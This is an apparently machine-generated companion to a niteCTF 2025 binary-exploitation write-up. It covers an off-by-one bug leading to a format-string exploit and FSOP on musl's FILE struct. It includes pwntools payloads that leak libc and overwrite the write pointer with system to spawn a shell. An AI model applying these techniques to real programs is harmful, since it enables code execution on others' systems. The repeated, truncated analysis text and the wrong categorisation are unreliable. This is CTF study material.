# Beating Yellow King With Musl In NG+

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1B2CE819B045B9C5`
> Repository: Cryptonite-MIT/niteCTF-2025
> Original path: binex/beating_yellow_king_with_musl_in_ng+/solution/README.md
> Source: https://github.com/Cryptonite-MIT/niteCTF-2025/blob/4843a9002bdabb7897a5a3d6ec8e225999dabf55/binex/beating_yellow_king_with_musl_in_ng+/solution/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** NiteCTF 2025
**Difficulty:** 

## Description

To get format string vector, our class must be D3rlord3 which is 0x00 This can be done by using the off-by-one vulnerability in make_char while entering name, where the null terminator is added at chars_read+1 which modifies class of player to 0x00

## Concept

To get format string vector, our class must be D3rlord3 which is 0x00 This can be done by using the off-by-one vulnerability in make_char while entering name, where the null terminator is added at chars_read+1 which modifies class of player to 0x00

## Objective

Reproduce the documented solution for Beating Yellow King With Musl In NG+ and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. format strings and FSOP
- 2. format strings and FSOP (command 2)
- 2. format strings and FSOP (command 3)

## Tools

python, gdb, strings, file, git

## Phases

### analysis: 2. format strings and FSOP

this payload leaks the libc address, since 0x404040 contains a heap pointer. here the offsets are calculated, and address of symbol stdout_FILE This is the source code for file struct At vfprintf+270, you can see call qword ptr[rbx+0x48] where rbx has file structure address. rdi also has adddress of the file structure, ie the flag that's why we make the flag E;sh; and change stdout+72 to system here we overwrite overwrite the write function pointer, with system and the flag with E;sh;\x00 to pre

```python
pl = b'%c'*8+b'%c%c%s..'+p64(0x404040) #leak libc
```

### analysis: 2. format strings and FSOP (command 2)

this payload leaks the libc address, since 0x404040 contains a heap pointer. here the offsets are calculated, and address of symbol stdout_FILE This is the source code for file struct At vfprintf+270, you can see call qword ptr[rbx+0x48] where rbx has file structure address. rdi also has adddress of the file structure, ie the flag that's why we make the flag E;sh; and change stdout+72 to system here we overwrite overwrite the write function pointer, with system and the flag with E;sh;\x00 to pre

```python
libc.address = unpack(r.recvuntil(b'@@@').split(b'%%%')[1][:6],'all') - (0x7f3dfab88ca0-0x00007f3dfaac7000)
log.info(f'libc @ {hex(libc.address)}')
log.info(f'stdout file @ {hex(libc.sym["__stdout_FILE"])}')
```

### analysis: 2. format strings and FSOP (command 3)

this payload leaks the libc address, since 0x404040 contains a heap pointer. here the offsets are calculated, and address of symbol stdout_FILE This is the source code for file struct At vfprintf+270, you can see call qword ptr[rbx+0x48] where rbx has file structure address. rdi also has adddress of the file structure, ie the flag that's why we make the flag E;sh; and change stdout+72 to system here we overwrite overwrite the write function pointer, with system and the flag with E;sh;\x00 to pre

```python
#write E;sh;\x00 where E is 0x45 part of the flag file struct
pl = b'%c'*8+b'%c%c%29489c%hn..'+p64(stderr_file+1)
action(0)
r.sendline(pl)
pl = b'%c'*8+b'%c%c%15198c%hn..'+p64(stderr_file+3)
action(0)
r.sendline(pl)

#change last 2 bytes of write ptr of file struct, points to a function for writing ?
offset_to_system = libc.sym['system'] & (0xffff)
print(hex(offset_to_system))

pl = b'%c'*8+f'%c%c%{offset_to_system-10}c%hn..'.encode()+p64(stderr_file+72)
print(len(pl))
action(0)
gdb.attach(r,'b *vfprintf+252')
r.sendline(pl)
```

## Source

- Repository: `Cryptonite-MIT/niteCTF-2025`
- Path: `binex/beating_yellow_king_with_musl_in_ng+/solution/README.md`
- Commit: `4843a9002bdabb7897a5a3d6ec8e225999dabf55`
- URL: https://github.com/Cryptonite-MIT/niteCTF-2025/blob/4843a9002bdabb7897a5a3d6ec8e225999dabf55/binex/beating_yellow_king_with_musl_in_ng+/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
